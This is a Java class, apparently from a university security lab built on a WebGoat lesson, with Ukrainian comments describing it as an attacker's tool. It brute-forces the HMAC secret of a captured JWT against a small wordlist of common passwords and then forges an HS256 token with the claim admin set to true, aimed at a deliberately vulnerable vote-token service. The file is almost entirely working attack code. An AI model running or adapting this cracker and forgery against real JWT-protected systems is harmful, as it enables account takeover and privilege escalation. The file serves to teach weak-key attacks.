package kpi.fict.bpz.rgr.v1_jwt_weakkey;

import io.jsonwebtoken.Jwts;
import io.jsonwebtoken.SignatureAlgorithm;
import javax.crypto.spec.SecretKeySpec;

/**
 * Інструмент зловмисника: офлайн-підбір ключа HMAC за словником і підробка токена.
 * Жодної взаємодії з чужими системами — працює лише над захопленим токеном.
 */
public final class JwtKeyCracker {

  /** Поширені словникові секрети (як у переліку SECRETS уроку WebGoat). */
  public static final String[] WORDLIST = {
    "secret", "password", "victory", "business", "available", "shipping", "washington", "admin"
  };

  private JwtKeyCracker() {}

  /**
   * Підбирає слово зі словника, яким підписано {@code capturedToken}.
   * @return знайдене слово або {@code null}, якщо жодне не підійшло.
   */
  public static String crackSecret(String capturedToken) {
    for (String word : WORDLIST) {
      try {
        Jwts.parserBuilder()
            .setSigningKey(VulnerableVoteTokenService.keyFrom(word))
            .build()
            .parseClaimsJws(capturedToken);
        return word; // підпис зійшовся — ключ знайдено
      } catch (Exception ignored) {
        // не той ключ — пробуємо наступний
      }
    }
    return null;
  }

  /** Підробляє токен із роллю admin, використовуючи підібране слово. */
  public static String forgeAdminToken(String crackedWord, String user) {
    SecretKeySpec key = VulnerableVoteTokenService.keyFrom(crackedWord);
    return Jwts.builder()
        .claim("user", user)
        .claim("admin", "true")
        .signWith(key, SignatureAlgorithm.HS256)
        .compact();
  }
}
